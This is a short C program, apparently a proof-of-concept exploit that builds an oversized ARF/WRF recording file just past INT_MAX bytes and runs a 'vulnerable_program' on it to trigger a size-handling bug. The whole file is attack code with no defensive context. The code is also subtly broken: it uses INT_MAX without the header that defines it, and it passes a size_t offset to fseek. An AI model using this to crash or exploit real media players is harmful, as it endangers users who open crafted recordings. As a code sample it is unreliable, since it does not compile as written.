#include <stdio.h>
#include <stdlib.h>

int main() {
    // Create a malicious ARF/WRF file with a large size
    const char *malicious_file = "malicious_recording.arf";
    FILE *file = fopen(malicious_file, "wb");
    if (!file) {
        perror("Failed to create file");
        return 1;
    }

    // Write a large number of bytes to simulate a large file
    fseek(file, (size_t)INT_MAX + 1, SEEK_SET);
    fputc(0, file);
    fclose(file);

    // Now, run the vulnerable program on this file
    system("./vulnerable_program malicious_recording.arf");

    return 0;
}
